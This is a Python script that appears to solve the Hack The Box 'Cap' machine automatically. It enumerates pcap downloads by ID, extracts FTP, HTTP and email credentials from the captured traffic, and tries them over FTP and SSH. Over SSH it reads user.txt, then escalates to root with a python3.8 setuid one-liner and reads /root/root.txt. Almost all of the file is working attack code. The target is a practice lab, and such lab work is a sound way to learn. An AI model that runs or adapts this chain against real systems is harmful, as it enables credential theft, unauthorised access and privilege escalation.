#!/usr/bin/env python3
"""
Script to iteratively download pcap files from a server until empty response
"""

import requests
import os
import argparse
from pathlib import Path
from ftplib import FTP
import paramiko
import socket
try:
    from scapy.all import rdpcap, TCP, UDP, Raw
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False


def test_ftp_login(host, username, password, port=21, timeout=5):
    """
    Test FTP login with given credentials
    
    Args:
        host: FTP server hostname
        username: Username to test
        password: Password to test
        port: FTP port (default: 21)
        timeout: Connection timeout in seconds
    
    Returns:
        True if login successful, False otherwise
    """
    try:
        ftp = FTP(timeout=timeout)
        ftp.connect(host, port)
        ftp.login(username, password)
        ftp.quit()
        return True
    except Exception:
        return False


def test_ssh_login(host, username, password, port=22, timeout=5):
    """
    Test SSH login with given credentials and explore user directory
    
    Args:
        host: SSH server hostname
        username: Username to test
        password: Password to test
        port: SSH port (default: 22)
        timeout: Connection timeout in seconds
    
    Returns:
        Dictionary with login status and findings, or None if failed
    """
    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(host, port=port, username=username, password=password, timeout=timeout, 
                    look_for_keys=False, allow_agent=False)
        
        result = {'success': True, 'cwd': None, 'user_txt': None, 'root_acquired': False, 'root_txt': None}
        
        # Get current working directory
        stdin, stdout, stderr = ssh.exec_command('pwd')
        cwd = stdout.read().decode('utf-8').strip()
        result['cwd'] = cwd
        
        # Check if user.txt exists
        stdin, stdout, stderr = ssh.exec_command('cat user.txt 2>/dev/null')
        user_txt_content = stdout.read().decode('utf-8').strip()
        if user_txt_content:
            result['user_txt'] = user_txt_content
        
        # Also check in common locations
        if not result['user_txt']:
            stdin, stdout, stderr = ssh.exec_command(f'cat {cwd}/user.txt 2>/dev/null')
            user_txt_content = stdout.read().decode('utf-8').strip()
            if user_txt_content:
                result['user_txt'] = user_txt_content
        
        # Check Desktop directory
        if not result['user_txt']:
            stdin, stdout, stderr = ssh.exec_command('cat ~/Desktop/user.txt 2>/dev/null')
            user_txt_content = stdout.read().decode('utf-8').strip()
            if user_txt_content:
                result['user_txt'] = user_txt_content
        
        # Attempt privilege escalation if user.txt was found
        if result['user_txt']:
            # Try privilege escalation using python3.8
            priv_esc_cmd = '/usr/bin/python3.8 -c \'import os; os.setuid(0); os.system("/bin/bash -c whoami")\' 2>/dev/null'
            stdin, stdout, stderr = ssh.exec_command(priv_esc_cmd)
            whoami_output = stdout.read().decode('utf-8').strip()
            
            if whoami_output == 'root':
                result['root_acquired'] = True
                
                # Try to get root.txt
                root_txt_cmd = '/usr/bin/python3.8 -c \'import os; os.setuid(0); os.system("/bin/cat /root/root.txt")\' 2>/dev/null'
                stdin, stdout, stderr = ssh.exec_command(root_txt_cmd)
                root_txt_content = stdout.read().decode('utf-8').strip()
                if root_txt_content:
                    result['root_txt'] = root_txt_content
        
        ssh.close()
        return result
        
    except Exception:
        return None


from pathlib import Path


def analyze_pcap_for_sensitive_data(pcap_file, file_id):
    """
    Analyze a pcap file for sensitive content like credentials, passwords, etc.
    
    Args:
        pcap_file: Path to the pcap file
        file_id: ID of the downloaded file
    
    Returns:
        Dictionary with findings or None if no sensitive data found
    """
    if not SCAPY_AVAILABLE:
        return None
    
    try:
        packets = rdpcap(pcap_file)
        findings = []
        credentials = {'username': None, 'password': None}  # Track extracted credentials
        seen_payloads = set()  # Avoid duplicate findings
        
        for i, packet in enumerate(packets):
            if packet.haslayer(Raw):
                payload = bytes(packet[Raw].load)
                payload_str = payload.decode('utf-8', errors='ignore')
                payload_lower = payload_str.lower()
                
                # Skip if we've seen this exact payload
                payload_hash = hash(payload)
                if payload_hash in seen_payloads:
                    continue
                
                # Check for FTP credentials (high confidence)
                if packet.haslayer(TCP):
                    if b'USER ' in payload and len(payload) > 5:
                        username = payload.split(b'USER ', 1)[1].strip()
                        if len(username) > 0:
                            username_str = username.decode('utf-8', errors='ignore')
                            if not credentials['username']:
                                credentials['username'] = username_str
                            findings.append({
                                'packet_num': i,
                                'type': 'FTP Username',
                                'protocol': 'FTP',
                                'content': username_str,
                                'severity': 'HIGH'
                            })
                            seen_payloads.add(payload_hash)
                            continue
                    
                    if b'PASS ' in payload and len(payload) > 5:
                        password = payload.split(b'PASS ', 1)[1].strip()
                        if len(password) > 0:
                            password_str = password.decode('utf-8', errors='ignore')
                            if not credentials['password']:
                                credentials['password'] = password_str
                            findings.append({
                                'packet_num': i,
                                'type': 'FTP Password',
                                'protocol': 'FTP',
                                'content': password_str,
                                'severity': 'CRITICAL'
                            })
                            seen_payloads.add(payload_hash)
                            continue
                    
                    # HTTP Basic Auth (high confidence)
                    if b'Authorization: Basic ' in payload:
                        auth_line = [line for line in payload_str.split('\n') if 'Authorization: Basic' in line]
                        if auth_line:
                            findings.append({
                                'packet_num': i,
                                'type': 'HTTP Basic Auth',
                                'protocol': 'HTTP',
                                'content': auth_line[0].strip(),
                                'severity': 'CRITICAL'
                            })
                            seen_payloads.add(payload_hash)
                            continue
                    
                    # Check for password in POST data (medium confidence)
                    if b'POST ' in payload and (b'password=' in payload_lower.encode() or b'passwd=' in payload_lower.encode()):
                        # Extract password parameter
                        if b'password=' in payload_lower.encode():
                            start = payload_lower.find('password=')
                            end = payload.find(b'&', start)
                            if end == -1:
                                end = len(payload)
                            pwd_data = payload[start:end].decode('utf-8', errors='ignore')
                            findings.append({
                                'packet_num': i,
                                'type': 'HTTP POST Password',
                                'protocol': 'HTTP',
                                'content': pwd_data[:100],
                                'severity': 'HIGH'
                            })
                            seen_payloads.add(payload_hash)
                            continue
                
                # Check for email credentials (SMTP/POP3/IMAP)
                if b'AUTH LOGIN' in payload or b'AUTH PLAIN' in payload:
                    findings.append({
                        'packet_num': i,
                        'type': 'Email Auth',
                        'protocol': 'SMTP/POP3/IMAP',
                        'content': payload[:150].decode('utf-8', errors='ignore'),
                        'severity': 'HIGH'
                    })
                    seen_payloads.add(payload_hash)
                    continue
        
        if findings:
            return {
                'file_id': file_id,
                'pcap_file': pcap_file,
                'total_packets': len(packets),
                'findings': findings,
                'credentials': credentials
            }
        
        return None
        
    except Exception as e:
        return None


def display_sensitive_findings(result):
    """
    Display sensitive data findings in a readable format
    
    Args:
        result: Dictionary containing analysis results
    """
    if not result:
        return
    
    # Display extracted credentials prominently
    if result.get('credentials'):
        creds = result['credentials']
        if creds.get('username') or creds.get('password'):
            print(f"  USERNAME: {creds.get('username', 'N/A')}")
            print(f"  PASSWORD: {creds.get('password', 'N/A')}")


def download_pcaps(host, start_id=0, output_dir="./pcaps", analyze=True, test_login=True):
    """
    Download pcap files iteratively from /download/{id} endpoint
    
    Args:
        host: The hostname/IP to download from (e.g., 'cap.htb')
        start_id: Starting ID for downloads (default: 0)
        output_dir: Directory to store downloaded pcap files
        analyze: Whether to analyze pcap files for sensitive data (default: True)
        test_login: Whether to test extracted credentials for FTP/SSH login (default: True)
    """
    # Create output directory if it doesn't exist
    Path(output_dir).mkdir(parents=True, exist_ok=True)
    
    current_id = start_id
    downloaded_count = 0
    files_with_sensitive_data = []
    
    print(f"Downloading from: http://{host}/download/{current_id}\n")
    
    while True:
        url = f"http://{host}/download/{current_id}"
        
        try:
            response = requests.get(url, timeout=10)
            
            # Only process successful responses (HTTP 200)
            if response.status_code != 200:
                break
            
            # Check if response is empty
            if not response.content or len(response.content) == 0:
                break
            
            # Save the file
            output_file = os.path.join(output_dir, f"capture_{current_id}.pcap")
            with open(output_file, 'wb') as f:
                f.write(response.content)
            
            file_size = len(response.content)
            downloaded_count += 1
            
            # Analyze for sensitive data if enabled
            has_sensitive_data = False
            if analyze:
                result = analyze_pcap_for_sensitive_data(output_file, current_id)
                if result:
                    has_sensitive_data = True
                    files_with_sensitive_data.append(result)
                    
                    # Display credentials immediately if found
                    if result.get('credentials'):
                        creds = result['credentials']
                        if creds.get('username') or creds.get('password'):
                            print(f"[ID: {current_id}]")
                            print(f"  USERNAME: {creds.get('username', 'N/A')}")
                            print(f"  PASSWORD: {creds.get('password', 'N/A')}")
                            
                            # Test login if enabled
                            if test_login and creds.get('username') and creds.get('password'):
                                username = creds['username']
                                password = creds['password']
                                
                                # Test FTP
                                if test_ftp_login(host, username, password):
                                    print(f"  ✓ FTP LOGIN SUCCESSFUL")
                                
                                # Test SSH
                                ssh_result = test_ssh_login(host, username, password)
                                if ssh_result and ssh_result.get('success'):
                                    print(f"  ✓ SSH LOGIN SUCCESSFUL")
                                    
                                    if ssh_result.get('cwd'):
                                        print(f"  CWD: {ssh_result['cwd']}")
                                    
                                    if ssh_result.get('user_txt'):
                                        print(f"  user.txt: {ssh_result['user_txt']}")
                                    else:
                                        print(f"  user.txt: None")
                                    
                                    # Display privilege escalation results
                                    if ssh_result.get('root_acquired'):
                                        print(f"  ✓ Root Privilege Acquired")
                                        if ssh_result.get('root_txt'):
                                            print(f"  root.txt: {ssh_result['root_txt']}")
                            
                            print()
            
            current_id += 1
            
        except requests.exceptions.RequestException:
            break
        except KeyboardInterrupt:
            print(f"\nInterrupted.")
            break
        except Exception:
            break


def main():
    parser = argparse.ArgumentParser(
        description="Download pcap files iteratively from a server"
    )
    parser.add_argument(
        '--host',
        type=str,
        default='cap.htb',
        help='Hostname or IP address (default: cap.htb)'
    )
    parser.add_argument(
        '--start-id',
        type=int,
        default=0,
        help='Starting ID for downloads (default: 0)'
    )
    parser.add_argument(
        '--output-dir',
        type=str,
        default='./pcaps',
        help='Output directory for pcap files (default: ./pcaps)'
    )
    parser.add_argument(
        '--no-analyze',
        action='store_true',
        help='Skip analysis of pcap files for sensitive data'
    )
    parser.add_argument(
        '--no-login-test',
        action='store_true',
        help='Skip testing extracted credentials for FTP/SSH login'
    )
    
    args = parser.parse_args()
    
    download_pcaps(args.host, args.start_id, args.output_dir, 
                   analyze=not args.no_analyze, test_login=not args.no_login_test)


if __name__ == "__main__":
    main()
